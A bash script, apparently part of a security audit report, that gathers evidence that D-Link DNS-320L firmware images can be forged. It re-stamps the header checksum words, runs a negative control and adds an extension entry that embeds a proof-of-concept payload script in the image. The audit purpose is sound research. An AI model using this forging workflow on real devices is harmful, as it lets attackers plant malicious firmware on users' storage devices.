#!/usr/bin/env bash
# Host-side forging evidence for B02-02: reproduce the four header checksum words of the vendor
# image, forge an image (same edit twice: with and without re-stamped checksums) and add an
# extension entry.  Run from the report directory; needs the unpacked firmware (unpack.sh).
# usage: bash poc/emu/host_evidence.sh <dir with zip/ and lab/fw/> <log file>
set -u
W=$1; LOG=$2; case "$LOG" in /*) ;; *) LOG=$PWD/$LOG;; esac
I=$(ls "$W"/zip/DLINK* | head -1); I=${I##*/}
F=poc/fw_image.py; N='DLINK_DNS320L(LW).1.09b06(3.07.0111.2017)'
T=$(mktemp -d); cp "$W"/zip/DLINK* "$T/$N"
cd "$T"
{
echo "\$ sha256sum DNS-320L_FW_v1.09b06.zip"; sha256sum /home/tangzhizhuo/FirmwareUpdateAudit/downloads/batch_02/dlink/DNS-320L_FW_v1.09b06.zip | cut -c1-64
echo "\$ sha256sum '$N'      # inner image, 45086592 bytes"; sha256sum "$N" | cut -c1-64
echo "\$ python3 $F parse '$N'"; python3 "$OLDPWD/$F" parse "$N"
echo "\$ python3 $F forge '$N' forged.img      # edit one uImage field, re-stamp the XOR words"
python3 "$OLDPWD/$F" forge "$N" forged.img | command grep -v "^section\|^magic\|^id bytes\|^file size"
echo "\$ python3 $F parse forged.img"; python3 "$OLDPWD/$F" parse forged.img
echo "\$ python3 $F break '$N' broken.img      # negative control: same edit, checksum words NOT re-stamped"
python3 "$OLDPWD/$F" break "$N" broken.img | command grep -E "UNCHANGED|BAD"
echo "\$ cmp -l '$N' forged.img | wc -l"; cmp -l "$N" forged.img | wc -l
echo "\$ cmp -l '$N' forged.img | head -4    # cmp counts from 1: 65 = 0x20 first checksum word, 133 = 0x84 uImage header CRC"
cmp -l "$N" forged.img | head -4
echo "\$ python3 $F addext forged.img ext.img /tmp poc.sh 755 1 poc/emu/payload/poc.sh"
python3 "$OLDPWD/$F" addext forged.img ext.img /tmp poc.sh 755 1 "$OLDPWD/poc/emu/payload/poc.sh" | command grep -E "extension entry|^section kernel"
} > "$LOG" 2>&1
rm -rf "$T"
cat "$LOG"
